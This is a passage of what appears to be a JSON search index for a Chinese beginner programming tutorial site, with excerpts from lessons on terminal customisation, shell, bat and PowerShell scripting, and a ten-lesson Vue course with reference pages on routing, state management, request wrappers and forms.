Network is unreachable 没有路由 网卡没配好 Docker 类 报错 意思 怎么办 提到"
 },
 {
  "t": "终端美化",
  "s": "终端 · 主题、别名、tmux",
  "u": "pages/100-terminal.html",
  "k": " 终端美化：把每天要用的东西调顺手 你每天要在终端里敲几十条命令。 它丑、难用，那是每天在受罪。 一、先说清楚\"美化\"到底美什么 很多人以为终端美化就是换个颜色。其实真正影响效率的是四件事： 层面 解决什么 收益 字体 看清 l 和 1 、 0 和 O 少犯低级错误 配色 区分命令、路径、报错 一眼找到重点 提示符 知道自己在哪、在什么分支 少敲 pwd 和 git status 别名 长命令变短 每天省几百次按键 颜色只是最后一层。 前三样才是\"顺手\"的来源。 二、为什么等宽字体必须注意 终端里的字符是等宽排列的。如果 i 和 W 宽度不同，表格会歪、缩进会乱。 更麻烦的是 易混字符 ： l (小写L) 1 (数字一) I (大写i) 0 (数字零) O (大写o) 很多编程字体会给这些字符加区分特征——比如 0 中间加个点， l 底部加个尾巴。 推荐的等宽字体： 字体 特点 Cascadia Code 微软出品，Windows Terminal 自带 JetBrains Mono 区分清楚，字重多 更纱黑体（Sarasa） 中文等宽，中英混排不歪 Fira Code 支持连字（ = 显示成箭头） ::: tip 中文用户特别注意 普通等宽字体里，一个汉字占两个英文字符宽度。如果字体不支持，中文会错位。 用「更纱黑体」这类中英文都等宽的字体，混排最好看。 ::: 三、配色：不是好"
 },
 {
  "t": "Shell 脚本入门",
  "s": "终端 · 变量、条件、循环、set -e",
  "u": "pages/188-shell.html",
  "k": " Shell 脚本入门 Linux 上的\"bat\"， 但比 bat 强得多。 一、脚本到底解决什么 bash 每天要做： cd /var/www/app git pull npm install npm run build systemctl restart myapp 五条命令，每天敲一遍。 写成脚本： ./deploy.sh —— 一条命令。 二、第一个脚本 bash !/bin/bash echo \"开始部署\" cd /var/www/app git pull npm install && npm run build systemctl restart myapp echo \"完成\" bash chmod +x deploy.sh ./deploy.sh ::: warn 第一行和权限都不能少 !/bin/bash 告诉系统用哪个解释器。 chmod +x 给执行权限—— 没有它，只能 bash deploy.sh 。 ::: 三、变量与引号 bash NAME=\"张三\" echo \"你好，$NAME\" echo \"你好，${NAME}\" 推荐加花括号 NOW=$(date +%F) 命令结果赋值 ::: danger 变量一定要加双引号 bash rm $FILE 文件名有空格时，会删错东西 rm \"$FILE\" ✅ 加引号，永远不亏。 ::: 四、判断 bash if ["
 },
 {
  "t": "脚本是什么",
  "s": "脚本 · 从一条命令到一串命令，前因后果",
  "u": "pages/10-bat.html",
  "k": " 脚本是什么：从一条命令到一串命令 这是「脚本」专题的第 1 篇。 先想清楚为什么要用脚本，再学怎么写。 一、问题的起点 你每天开机可能都做这几件事： 1. 打开 D:\\学习电脑 2. 打开 VS Code 3. 打开终端，cd 到项目，npm run dev 4. 打开浏览器，访问 localhost:5173 每天 30 秒 × 300 天 = 2.5 小时。 一年浪费在两个半小时的重复动作上。 脚本就是解决这个的： 把你敲过的命令记下来，让电脑替你敲。 二、脚本的本质 ::: tip 一句话 脚本 = 一个装着命令的文本文件。 双击它，系统把里面的命令按顺序执行一遍。 ::: 没有任何魔法。它不\"编译\"、不\"运行在虚拟机里\"，就是 逐行执行 。 你手动：打开cmd → 敲A → 回车 → 敲B → 回车 脚本： 双击 → 系统替你敲A、敲B 三、为什么 Windows 用 .bat Windows 的命令行解释器叫 cmd.exe ，它认识的脚本格式是 .bat 或 .cmd 。 这个格式可以追溯到 MS DOS（1981 年） ——那时候还没有图形界面，所有操作都靠敲命令。 .bat 就是当时\"把命令写进文件\"的产物。 它很老，但一直活着 ，因为： 每个 Windows 都自带，不用装任何东西 双击就能跑 操作文件、启动程序足够了 四、脚本能干的三类事 类型 例子 启动 一"
 },
 {
  "t": "bat 语法详解",
  "s": "脚本 · 变量、判断、循环、参数、函数",
  "u": "pages/10b-bat-syntax.html",
  "k": " bat 语法详解 变量、判断、循环、参数、函数—— bat 也能写正经程序。 ::: tip 前置知识 先看 [脚本是什么](10 bat.html)。 ::: 一、注释与输出 bat @echo off rem 这是注释（推荐） :: 这也是注释（行首两个冒号，更快） echo 普通输出 echo. 输出空行 echo 带空格的 文字 ::: warn @echo off 要放第一行 不加它，每条命令本身也会被打印出来： C:\\ echo 你好 你好 C:\\ pause 请按任意键继续... 加了它，只显示结果。 ::: 二、变量 bat @echo off set NAME=张三 set PATH_D=%CD%\\output echo 你好，%NAME% echo 输出目录：%PATH_D% 要点 说明 set 名=值 等号两边 不能有空格 （有空格会变成变量名的一部分） %名% 使用变量，两边加百分号 中文变量名 不推荐 ，容易乱码 常用内置变量 变量 含义 %CD% 当前目录 %DATE% 日期 %TIME% 时间 %USERNAME% 用户名 %TEMP% 临时目录 %1 %2 第 1、2 个参数 三、参数 bat @echo off rem 用法：脚本.bat 参数1 参数2 echo 第一个参数：%1 echo 第二个参数：%2 echo 全部参数：% 拖文件到 b"
 },
 {
  "t": "bat 实战案例",
  "s": "脚本 · 五个能直接用的脚本",
  "u": "pages/10c-bat-practice.html",
  "k": " bat 实战案例 五个能直接拿去用的脚本， 每个都带解释。 ::: tip 前置知识 先看 [bat 语法详解](10b bat syntax.html)。 ::: 案例一：一键开工 需求 ：打开学习目录、Obsidian、一个终端。 bat @echo off rem 打开学习目录 start \"\" explorer.exe \"D:\\学习电脑\" rem 打开 Obsidian start \"\" \"%LOCALAPPDATA%\\Programs\\Obsidian\\Obsidian.exe\" rem 打开终端并进入项目目录 start \"\" cmd /k \"cd /d D:\\学习电脑\\03_Vue\\vue学习\\vue study\" rem 稍等一下，让窗口别叠在一起 ping n 3 127.0.0.1 nul exit ::: tip start \"\" 的两个引号 第一个引号是\"窗口标题\"（留空），第二个才是路径。 不加第一个空引号，路径带空格时会出错。 ::: 案例二：批量重命名 需求 ：把当前目录所有 .jpg 改成 照片_编号.jpg 。 bat @echo off setlocal enabledelayedexpansion set N=0 for %%f in ( .jpg) do ( set /a N+=1 set NAME=照片_!N!.jpg echo %%f "
 },
 {
  "t": "PowerShell 入门",
  "s": "脚本 · 对象、管道、JSON、错误处理",
  "u": "pages/10d-powershell.html",
  "k": " PowerShell 入门 bat 能做的它都能做， bat 做不到的它也能。 ::: tip 前置知识 先看 [bat 语法详解](10b bat syntax.html)。 ::: 一、为什么需要 PowerShell 局限 bat PowerShell 处理对象 只能处理文本 能处理对象 管道 传文本 传对象 网络请求 做不到 Invoke RestMethod JSON 很难 ConvertFrom Json 错误处理 只有 ERRORLEVEL try/catch ::: tip 一句话 bat 的世界里一切都是字符串；PowerShell 的世界里一切都是对象。 ::: 二、第一个脚本 新建 test.ps1 ： powershell Write Host \"你好\" 运行： powershell powershell ExecutionPolicy Bypass File test.ps1 ::: warn 执行策略 Windows 默认禁止运行 ps1 脚本（安全考虑）。 三种解决： ① 单次绕过： ExecutionPolicy Bypass ② 当前用户放开： Set ExecutionPolicy RemoteSigned Scope CurrentUser ③ 右键 → 使用 PowerShell 运行 ::: 三、基本语法 powershell 变量（不用"
 },
 {
  "t": "Vue 学习路线",
  "s": "Vue 课程 · 从网页开始，十课走完",
  "u": "pages/vue00-track.html",
  "k": " Vue 学习路线：从\"网页是什么\"到做出一个项目 不做完这十课， 你写的 Vue 只是抄来的。 ![十课，从网页开始](../assets/img/c vue.svg) 一、这门课假设你什么都不会 如果你： 不知道 HTML 是什么 没写过 CSS 只会一点点 JavaScript 没关系，这门课从网页开始讲。 二、学完能做什么 阶段 能力 第 1~3 课 能做出一个静态网页（有样式、有交互） 第 4~6 课 能用 Vue 写响应式页面 第 7~9 课 能拆组件、做路由、接接口 第 10 课 能独立完成一个完整项目 三、课程顺序 课 标题 学完你会 01 [网页是什么：HTML](vue01 html.html) 写出有结构的页面 02 样式：CSS 基础 让页面好看 03 交互：JavaScript 让页面会动 04 Vue 是什么 理解\"数据驱动界面\" 05 模板与指令 把数据画到页面上 06 事件与列表 处理点击、渲染列表 07 组件 把页面拆成积木 08 路由 做出多页面应用 09 请求与状态 接后端、管数据 10 项目实战 做出一个能给别人看的东西 ::: tip 为什么先学 HTML/CSS/JS 很多人直接学 Vue，结果一遇到样式问题就卡住—— 因为地基是空的。 前三课是地基，不能跳。 ::: 四、和已有页面的关系 本站有一套 Vue 相关页： 类型 用途 这门课"
 },
 {
  "t": "第 1 课：网页是什么",
  "s": "Vue 课程 · HTML 标签、结构、第一个页面",
  "u": "pages/vue01-html.html",
  "k": " 第 1 课：网页是什么（HTML） 你在浏览器里看到的一切， 本质都是一个文本文件。 这一课在整条路的哪里 第1课 HTML ← 你在这里 第2课 CSS 第3课 JavaScript 第4课 Vue 一、浏览器在做什么 你打开 baidu.com ，浏览器做了三件事： 1. 下载一个文本文件（HTML） 2. 按里面的\"标记\"把内容排出来 3. 加载样式和脚本，让它好看、能点 网页 = 文本 + 规则。 二、写第一个网页 新建一个文件 index.html ，用记事本或 VS Code 打开，写： html <!DOCTYPE html <html lang=\"zh CN\" <head <meta charset=\"UTF 8\" <title 我的第一个网页</title </head <body <h1 你好，世界</h1 <p 这是我写的第一个网页。</p </body </html 双击它，浏览器会打开，显示一个标题和一段话。 ::: warn 后缀必须是 .html index.txt 打开是纯文本，浏览器不会渲染。 ::: 三、HTML 的基本形状 <!DOCTYPE html 告诉浏览器\"这是 HTML5\" <html 整个文档 <head 给浏览器看的信息（不显示） <meta charset 字符编码，不写会乱码 <title 标签页上的名字 </head <b"
 },
 {
  "t": "第 2 课：样式 CSS",
  "s": "Vue 课程 · 选择器、盒子模型、居中、响应式",
  "u": "pages/vue02-css.html",
  "k": " 第 2 课：样式 CSS 上一课的页面， 内容对了，但丑。 这一课在整条路的哪里 第1课 HTML 第2课 CSS ← 你在这里 第3课 JavaScript 一、CSS 是什么 给 HTML 加样式的语言。 HTML → 结构和内容 CSS → 长什么样（颜色、大小、位置） 三处都能写，但推荐第三种： html <! ① 行内样式（少用） <h1 style=\"color: red\" 标题</h1 <! ② 页面内 style（简单页面用） <style h1 { color: red; } </style <! ③ 独立文件（推荐） <link rel=\"stylesheet\" href=\"style.css\" css / style.css / h1 { color: red; } ::: tip 为什么推荐独立文件 结构和样式分开 ，改颜色不用翻 HTML。 而且浏览器能缓存 CSS 文件。 ::: 二、一条 CSS 规则长什么样 css 选择器 { 属性: 值; 属性: 值; } css h1 { color: dd7a4e; font size: 32px; } 读作：把所有 h1 的文字变成橙色、32 像素大。 三、三种选择器 css / 标签选择器：所有 p / p { line height: 1.8; } / 类选择器：class=\"card\" 的元素（最常用"
 },
 {
  "t": "第 3 课：JavaScript",
  "s": "Vue 课程 · 变量、函数、DOM、事件",
  "u": "pages/vue03-js.html",
  "k": " 第 3 课：JavaScript HTML 管结构，CSS 管样子， JS 管\"点了会怎样\"。 这一课在整条路的哪里 第1课 HTML 第2课 CSS 第3课 JavaScript ← 你在这里 第4课 Vue 一、为什么需要 JS 上一课的页面，不管你怎么点， 它什么都不做 。 因为 HTML 是\"死的\"——它只描述\"有什么\"，不描述\"会怎样\"。 需求 谁来管 页面上有按钮 HTML 按钮是圆的、橙色 CSS 点按钮数字加一 JavaScript 二、第一个 JS 写在 HTML 里 （最简单）： html <!DOCTYPE html <html <body <button id=\"btn\" 点我</button <script document.getElementById(\"btn\").onclick = function () { alert(\"你点了我\"); }; </script </body </html 关键： <script 放在 <body 末尾 ，这样按钮已经存在了。 ::: warn 放 head 里会报错 <script 在 <head 里时，下面的按钮还没被解析。 document.getElementById(\"btn\") 会拿到 null ，然后报错。 要么放底部，要么加 defer 。 ::: 三、变量 js let count = 0; //"
 },
 {
  "t": "第 4 课：Vue 是什么",
  "s": "Vue 课程 · 数据驱动界面、ref、第一个应用",
  "u": "pages/vue04-vue.html",
  "k": " 第 4 课：Vue 是什么 上一课的计数器， 每次改数据都要手动同步界面。 这一课在整条路的哪里 第3课 JavaScript 第4课 Vue ← 你在这里 第5课 模板与指令 一、先看手动同步有多烦 上一课的例子，三个按钮各自改 count ，然后都要调 render() 。 如果界面有 10 个地方显示这个数字呢？ js count++; document.getElementById(\"a\").textContent = count; document.getElementById(\"b\").textContent = count; document.getElementById(\"c\").textContent = count; // …… 漏一处，就是 bug。 二、Vue 的做法：不碰 DOM html <div id=\"app\" <p {{ count }}</p <button @click=\"count++\" +1</button </div <script src=\"https://unpkg.com/vue@3/dist/vue.global.js\" </script <script const { createApp, ref } = Vue; createApp({ setup() { const count = ref(0); return { cou"
 },
 {
  "t": "第 5 课：模板与指令",
  "s": "Vue 课程 · 插值、v-bind、v-model、v-for",
  "u": "pages/vue05-template.html",
  "k": " 第 5 课：模板与指令 上一课的 v if 、 v for 、 @click —— 现在把它们一个个讲清楚。 这一课在整条路的哪里 第4课 Vue 是什么 第5课 模板与指令 ← 你在这里 第6课 事件与列表（进阶） 一、模板是什么 模板 = 写在 HTML 里的\"带占位符的页面\"。 html <div id=\"app\" <h1 {{ title }}</h1 </div Vue 会把 {{ title }} 换成真实的值，然后渲染到页面上。 你写\"长什么样\"，Vue 负责\"变成真的\"。 二、插值： {{ }} 里能放什么 html {{ name }} 变量 {{ count + 1 }} 表达式 {{ price 0.8 }} 计算 {{ isOk ? \"是\" : \"否\" }} 三元 {{ list.length }} 属性 不能放 ： html {{ if (x) {} }} ❌ 不能写语句 {{ let a = 1 }} ❌ 不能声明 ::: warn 复杂逻辑别写模板里 html <! ❌ 太长 {{ list.filter(i = i.done).map(i = i.name).join(\"、\") }} <! ✅ 用 computed {{ doneNames }} ::: 三、指令： v 开头的属性 指令 = 告诉 Vue \"这个元素该怎么做\"。 指令 作用 v b"
 },
 {
  "t": "第 6 课：事件与列表进阶",
  "s": "Vue 课程 · 修饰符、增删改、computed 与 watch",
  "u": "pages/vue06-event.html",
  "k": " 第 6 课：事件与列表进阶 上一课会绑事件、会渲染列表了。 这一课把它们用到位。 这一课在整条路的哪里 第5课 模板与指令 第6课 事件与列表进阶 ← 你在这里 第7课 组件 一、事件的三层 html <button @click=\"count++\" 最简单</button <button @click=\"add(1)\" 传参数</button <button @click=\"handler\" 传函数引用</button js function handler(event) { console.log(event.target); // 被点的元素 } ::: warn 加括号和不加括号的区别 html <button @click=\"doIt\" ✅ 点击时执行 <button @click=\"doIt()\" ❌ 渲染时立即执行 要传参才加括号 ： @click=\"doIt(1)\" 。 ::: 二、拿到原生事件对象 html <button @click=\"handle($event)\" 点我</button <input @keyup=\"onKey($event)\" js function handle(e) { console.log(e.target); // 元素 console.log(e.key); // 按了哪个键（键盘事件） } 三、事件修饰符（省很多代码） ht"
 },
 {
  "t": "第 7 课：组件",
  "s": "Vue 课程 · props、emit、插槽、切到 Vite",
  "u": "pages/vue07-component.html",
  "k": " 第 7 课：组件 页面拆成积木， 每块只管自己那点事。 这一课在整条路的哪里 第5课 模板与指令 第6课 事件与列表 第7课 组件 ← 你在这里 第8课 路由 一、为什么要拆组件 上一课的待办清单，如果再加上： 登录框、导航栏、卡片列表、弹窗、分页器…… 一个文件 800 行，改一个地方要翻半天。 组件 = 把页面拆成独立的小块，每块有自己的模板、逻辑、样式。 页面 ├── 导航栏 NavBar ├── 待办列表 TodoList │ └── 待办项 TodoItem └── 弹窗 Dialog 二、先切换到 Vite（必须了） CDN 版写不了 .vue 文件， 组件必须上工具链 。 bash npm create vite@latest my app template vue cd my app npm install npm run dev 浏览器打开终端提示的地址（通常 http://localhost:5173 ）。 目录结构 ： my app/ ├── index.html ├── package.json ├── vite.config.js └── src/ ├── main.js 入口 ├── App.vue 根组件 └── components/ 放组件 ::: tip 第一次跑不起来 ① 先确认装了 Node（ node v ） ② 必须在项目目录里跑命令 "
 },
 {
  "t": "第 8 课：路由",
  "s": "Vue 课程 · router-view、跳转、守卫、懒加载",
  "u": "pages/vue08-router.html",
  "k": " 第 8 课：路由 一个项目不可能只有一页。 路由负责\"去哪一页\"。 这一课在整条路的哪里 第6课 事件与列表 第7课 组件 第8课 路由 ← 你在这里 第9课 请求与状态 一、传统多页 vs 单页应用 传统网站 ：点链接 → 浏览器请求新页面 → 整页刷新 （白屏一下）。 单页应用（SPA） ：点链接 → JS 拦下来 → 只换中间的内容 。 多页 单页 体验 每次刷新 顺滑 首屏 快 慢（要下全部 JS） SEO 好 需要额外处理 Vue 项目基本都是单页。 二、装 vue router bash npm install vue router@4 src/router/index.js ： js import { createRouter, createWebHistory } from \"vue router\"; const routes = [ { path: \"/\", component: () = import(\"../views/Home.vue\") }, { path: \"/about\", component: () = import(\"../views/About.vue\") }, { path: \"/:pathMatch(. ) \", component: () = import(\"../views/NotFound.vue\") } ]; const route"
 },
 {
  "t": "第 9 课：请求与状态",
  "s": "Vue 课程 · 封装 axios、三态处理、Pinia",
  "u": "pages/vue09-request.html",
  "k": " 第 9 课：请求与状态 前面所有数据都是写死的。 这一课让页面能拿到真数据。 这一课在整条路的哪里 第7课 组件 第8课 路由 第9课 请求与状态 ← 你在这里 第10课 项目实战 一、先看看\"假数据\"的问题 js const list = ref([ { id: 1, name: \"张三\" }, { id: 2, name: \"李四\" } ]); 刷新页面就没了，改数据也不会保存。 真实项目里，数据在服务器上—— 页面要发请求去拿。 二、装 axios bash npm install axios 最简单的用法： js import axios from \"axios\"; const res = await axios.get(\"/api/students\"); console.log(res.data); 三、为什么不直接在组件里调 每个组件都写一遍，会有四个问题： js // A 组件 const res = await axios.get(\"http://localhost:3000/api/list\"); if (res.data.code === 0) list.value = res.data.data; // B 组件 —— 地址又写一遍 // C 组件 —— 错误处理又写一遍 问题 后果 地址散落各处 换域名要改几十处 token 每次手动加 漏一处就 401 "
 },
 {
  "t": "第 10 课：项目实战",
  "s": "Vue 课程 · 从零做出一个后台管理",
  "u": "pages/vue10-project.html",
  "k": " 第 10 课：项目实战 十课走完， 做出一个能给别人看的东西。 这一课在整条路的哪里 第8课 路由 第9课 请求与状态 第10课 项目实战 ← 终点 一、做什么 学生信息管理系统 （小一号的后台） 登录页 └── 主布局（侧栏 + 内容） ├── 学生列表（搜索 + 分页 + 删除） └── 学生详情 功能不多，但把前面九课全用上了。 二、建项目 bash npm create vite@latest admin template vue cd admin npm install npm install vue router pinia axios npm run dev 三、目录结构 src/ ├── api/ │ └── student.js ├── components/ │ └── PageHeader.vue ├── layouts/ │ └── MainLayout.vue ├── router/ │ └── index.js ├── stores/ │ └── user.js ├── utils/ │ └── request.js ├── views/ │ ├── Login.vue │ ├── StudentList.vue │ └── StudentDetail.vue ├── App.vue └── main.js 先建文件夹，再写文件——不然会乱。 四、假数"
 },
 {
  "t": "网页三件套",
  "s": "网页与 Vue · HTML / CSS / JavaScript 的最小必需",
  "u": "pages/11-web-basic.html",
  "k": " 网页三件套 在学 Vue 之前，先要知道网页是由什么组成的。 这一篇只讲最小必需。 三个文件，三种职责 文件 语言 管什么 比方 .html HTML 有什么 （结构） 房子的墙和房间 .css CSS 长什么样 （样式） 刷墙、摆家具 .js JavaScript 能干什么 （行为） 开关、水电 一个最简单的网页就是三个文件： html <! index.html <!DOCTYPE html <html <head <link rel=\"stylesheet\" href=\"style.css\" </head <body <h1 你好</h1 <button id=\"btn\" 点我</button <p id=\"out\" </p <script src=\"app.js\" </script </body </html css / style.css / h1 { color: 4f46e5; } button { padding: 8px 16px; border radius: 8px; } js // app.js document.getElementById('btn').onclick = function () { document.getElementById('out').textContent = '你点了我！'; }; HTML：标签就是「盒子」 html <"
 },
 {
  "t": "Vue 是什么",
  "s": "网页与 Vue · 为什么前端要用框架",
  "u": "pages/12-vue.html",
  "k": " Vue 是什么 不用框架也能做网页， 但页面一复杂就撑不住了。 一、原生 JS 的痛 js // 数据变了，手动更新页面 let count = 0 document.getElementById('num').textContent = count button.onclick = () = { count++ document.getElementById('num').textContent = count // 又写一遍 document.getElementById('tip').style.display = count 5 ? 'block' : 'none' } 数据有 5 个，界面有 8 处， 每次改数据都要手动同步 8 处。 漏一处就是 bug。 二、Vue 的思路：声明式 vue <template <p {{ count }}</p <p v if=\"count 5\" 超过 5 了</p <button @click=\"count++\" +1</button </template <script setup import { ref } from 'vue' const count = ref(0) </script 你只描述\"界面长什么样\"，数据变了 Vue 自己更新。 方式 你写什么 命令式（原生） 怎么一步步改 DOM 声明式（Vue） 界面应该是什"
 },
 {
  "t": "模板与响应式",
  "s": "网页与 Vue · {{ }}、ref、v-bind",
  "u": "pages/13-vue-template.html",
  "k": " 模板与响应式 ::: tip 这一篇是速查 想系统学，走课程： [Vue 第 5 课：模板与指令](vue05 template.html) 。 本篇适合「已经会写、忘了某个细节」时来翻。 ::: 这一篇是 Vue 的地基。 看懂它，后面全部顺。 插值：把数据放到页面上 vue <script setup import { ref } from 'vue' const name = ref('张三') const age = ref(18) </script <template <p 我叫 {{ name }}，今年 {{ age }} 岁</p <p 明年 {{ age + 1 }} 岁</p </template {{ }} 里可以放任何 JS 表达式 ：加减、三元、调函数。 ::: warn 不能放语句 {{ if (x) {} }} 是错的。 {{ }} 里只能放 有返回值 的表达式： ✅ {{ age 18 ? '成年' : '未成年' }} ❌ {{ if (age 18) { ... } }} ::: ref：让数据「活」起来 js import { ref } from 'vue' const count = ref(0) // 定义一个响应式变量 为什么要 ref ？ 因为普通的 let count = 0 改了之后，Vue 不知道，界面不会更新。 ::: ti"
 },
 {
  "t": "事件与列表",
  "s": "网页与 Vue · @click、v-if、v-for",
  "u": "pages/14-vue-event.html",
  "k": " 事件、条件与列表 ::: tip 这一篇是速查 想系统学，走课程： [Vue 第 6 课：事件与列表进阶](vue06 event.html) 。 本篇适合「已经会写、忘了某个细节」时来翻。 ::: 页面上最常写的三件事： 点了做什么、什么情况下显示、一列怎么渲染。 一、事件绑定 vue <button @click=\"count++\" +1</button <button @click=\"add(1)\" 加一</button <button @click=\"handleClick\" 调用方法</button @click 是 v on:click 的简写。 写法 说明 @click=\"count++\" 内联表达式 @click=\"add(1)\" 调用方法 @click=\"handleClick\" 传方法引用（事件对象自动传） ::: warn 别写成 @click=\"handleClick()\" 带括号会 立即执行 ，而不是\"点击时执行\"。 要传参就写成 @click=\"handleClick(1)\" ，此时想拿事件对象用 $event 。 ::: 二、事件对象 vue <button @click=\"handle($event)\" 点我</button js function handle(e) { console.log(e.target) // 被点的元素 console"
 },
 {
  "t": "组件",
  "s": "网页与 Vue · 把页面拆成积木",
  "u": "pages/15-vue-component.html",
  "k": " 组件 ::: tip 这一篇是速查 想系统学，走课程： [Vue 第 7 课：组件](vue07 component.html) 。 本篇适合「已经会写、忘了某个细节」时来翻。 ::: 组件 = 可复用的界面块 。就像乐高，一个按钮、一张卡片，都能做成组件。 为什么要拆 一个页面写上千行，改一处要找半天。拆成组件后： 页面 ├── 头部 Header ├── 列表 List │ └── 每一项 Item └── 底部 Footer 每个文件几十行， 谁的事谁管 。 定义和使用一个组件 新建 src/components/Card.vue ： vue <script setup defineProps({ title: String, desc: String }) </script <template <div class=\"card\" <h3 {{ title }}</h3 <p {{ desc }}</p </div </template 在 App.vue 里用： vue <script setup import Card from './components/Card.vue' </script <template <Card title=\"第一张卡片\" desc=\"这是描述\" / <Card title=\"第二张卡片\" desc=\"复用一次\" / </template "
 },
 {
  "t": "路由与请求",
  "s": "网页与 Vue · 多页面 + 拿数据",
  "u": "pages/16-vue-router.html",
  "k": " 路由：单页应用怎么\"换页\" 地址变了、页面变了， 但浏览器没有重新加载。 一、传统多页 vs 单页 多页 ： 点链接 → 浏览器请求新页面 → 整个页面重新加载 → 白屏一下 单页（SPA） ： 点链接 → JS 拦下来 → 换掉组件 → 只有内容区变化 体验更顺，但代价是首次加载变慢、SEO 要额外处理。 二、不刷新页面怎么改地址 浏览器提供两个 API： js history.pushState({}, '', '/user/1') // 改地址，不留刷新 history.replaceState({}, '', '/login') // 替换当前记录 window.onpopstate = () = { / 后退时触发 / } Vue Router 就是在这些 API 上封装的。 三、两种模式 js createWebHistory() // /user/1 需要服务端配合 createWebHashHistory() // / /user/1 不需要 history hash 地址美观 ✅ ❌ 带 刷新 404 需要配服务端 不会 SEO 好 差 ::: warn history 模式必须配 nginx nginx location / { try_files $uri $uri/ /index.html; } 不配的话，刷新子页面就是 404。 ::: 四、路由表 js"
 },
 {
  "t": "组合式 API 深入",
  "s": "网页与 Vue · ref/reactive、computed、composable",
  "u": "pages/118-vue-composition.html",
  "k": " 组合式 API 深入 Vue 3 的核心变化。 理解了它，组件就不难了。 ::: tip 前置知识 先看 [模板与响应式](13 vue template.html)、[组件](15 vue component.html)。 ::: 一、两种写法 选项式（Vue 2 风格）： js export default { data() { return { count: 0 } }, computed: { double() { return this.count 2 } }, methods: { add() { this.count++ } }, mounted() { console.log('挂载') } } 组合式（Vue 3 推荐）： js import { ref, computed, onMounted } from 'vue' const count = ref(0) const double = computed(() = count.value 2) function add() { count.value++ } onMounted(() = console.log('挂载')) ::: tip 为什么叫\"组合\" 选项式 ：同一个功能的代码被拆到 data / methods / mounted 三个地方。 组合式 ：一个功能的代码写在一起，容易抽出来复用。 :"
 },
 {
  "t": "生命周期",
  "s": "网页与 Vue · 四个阶段、必须清理的三样东西",
  "u": "pages/119-vue-lifecycle.html",
  "k": " 生命周期 组件从创建到销毁， 每个阶段都有钩子。 ::: tip 前置知识 先看 [组合式 API 深入](118 vue composition.html)。 ::: 一、四个主要阶段 创建 → 挂载 → 更新 → 卸载 ↑ ↑ 最常见 要清理 二、常用钩子 钩子 时机 常见用途 onBeforeMount 挂载前 少用 onMounted DOM 已渲染 发请求、初始化图表 onBeforeUpdate 数据变了，DOM 还没更新 少用 onUpdated DOM 已更新 少用（容易死循环） onBeforeUnmount 卸载前 清理 onUnmounted 已卸载 清定时器、解绑事件 vue <script setup import { onMounted, onUnmounted } from 'vue' onMounted(() = { console.log('组件出现了') }) onUnmounted(() = { console.log('组件没了') }) </script 三、为什么在 onMounted 里发请求 因为那时 DOM 已经存在 ： js onMounted(async () = { const res = await axios.get('/api/list') list.value = res.data }) ::: warn 别在 se"
 },
 {
  "t": "状态管理",
  "s": "网页与 Vue · provide/inject、Pinia、持久化",
  "u": "pages/120-vue-state.html",
  "k": " 状态管理 组件多了， 数据传来传去就乱了。 状态管理解决这个。 ::: tip 前置知识 先看 [组件](15 vue component.html)、[组合式 API 深入](118 vue composition.html)。 ::: 一、问题从哪来 App ├── Header（要显示用户名） ├── Sidebar（要显示用户名） └── Content └── Card（要显示用户名） 用户名要一层层传下去： props 钻透（prop drilling） 。 三层以上就难受了。而且兄弟组件之间没法直接传。 二、三种方案 方案 适合 复杂度 provide / inject 少数层级、简单数据 低 Pinia 全局状态（用户、购物车、主题） 中 事件总线 已不推荐（Vue 3 移除） — 三、provide / inject 父组件提供，任意深度的后代都能拿。 js // 祖先 import { provide, ref } from 'vue' const theme = ref('light') provide('theme', theme) js // 后代（任意层级） import { inject } from 'vue' const theme = inject('theme', 'light') // 第二个参数是默认值 ::: warn 它不是响应式的容"
 },
 {
  "t": "路由深入",
  "s": "网页与 Vue · 两种模式、守卫、参数、懒加载",
  "u": "pages/123-vue-router-deep.html",
  "k": " 路由深入 从\"能跳转\"到\"跳得对、跳得快\"。 ::: tip 前置知识 先看 [路由与请求](16 vue router.html)。 ::: 一、两种路由模式 模式 地址样子 需要服务端配合 history example.com/user/1 需要 （否则刷新 404） hash example.com/ /user/1 不需要 js const router = createRouter({ history: createWebHistory(), // 或 createWebHashHistory() routes }) ::: warn history 模式刷新 404 因为服务器找不到 /user/1 这个文件。 nginx 加 try_files $uri $uri/ /index.html; 解决。 ::: 二、路由配置的几种写法 js const routes = [ { path: '/', component: Home }, // 动态参数 { path: '/user/:id', component: User }, // 多个参数 { path: '/post/:category/:id', component: Post }, // 可选参数 { path: '/list/:page?', component: List }, // 嵌套 { pat"
 },
 {
  "t": "请求封装与拦截器",
  "s": "网页与 Vue · baseURL、token、统一错误",
  "u": "pages/124-vue-request.html",
  "k": " 请求封装与拦截器 ::: tip 这一篇是速查 想系统学，走课程： [Vue 第 9 课：请求与状态](vue09 request.html) 。 本篇适合「已经会写、忘了某个细节」时来翻。 ::: 每个组件都写一遍 axios.get ？ 该封装了。 ::: tip 前置知识 先看 [路由与请求](16 vue router.html)、[接口联调与跨域](72 cors.html)。 ::: 一、直接用的三个问题 js // 每个组件里都这样写 const res = await axios.get('/api/list') if (res.data.code === 0) { list.value = res.data.data } 问题： 1. baseURL 到处写 （换域名要改几十处） 2. 错误处理重复 （每个请求都写 try/catch） 3. token 每个请求手动加 二、封装一个 request.js js // utils/request.js import axios from 'axios' import { ElMessage } from 'element plus' const service = axios.create({ baseURL: import.meta.env.VITE_API_URL '/api', timeout: 10000"
 },
 {
  "t": "表单与校验",
  "s": "网页与 Vue · v-model、修饰符、规则校验",
  "u": "pages/125-vue-form.html",
  "k": " 表单与校验 ::: tip 这一篇是速查 想系统学，走课程： [Vue 第 6 课：事件与列表](vue06 event.html) 。 本篇适合「已经会写、忘了某个细节」时来翻。 ::: 表单是\"用户输入\"的入口， 也是最容易出 bug 的地方。 ::: tip 前置知识 先看 [UI 组件库](73 ui lib.html)、[事件与列表](14 vue event.html)。 ::: 一、双向绑定 vue <input v model=\"form.name\" <textarea v model=\"form.desc\" </textarea <select v model=\"form.city\" <option value=\"bj\" 北京</option </select <input type=\"checkbox\" v model=\"form.agree\" <input type=\"radio\" v model=\"form.gender\" value=\"male\" v model = :value + @input 的语法糖。 二、修饰符 vue <input v model.trim=\"form.name\" 去首尾空格 <input v model.number=\"form.age\" 转数字 <input v model.lazy=\"form.name\" 失焦才更新 :"
 },
 {
  "t": "项目实战：后台管理",
  "s": "网页与 Vue · 从零搭一个能讲的项目",
  "u": "pages/126-vue-project.html",
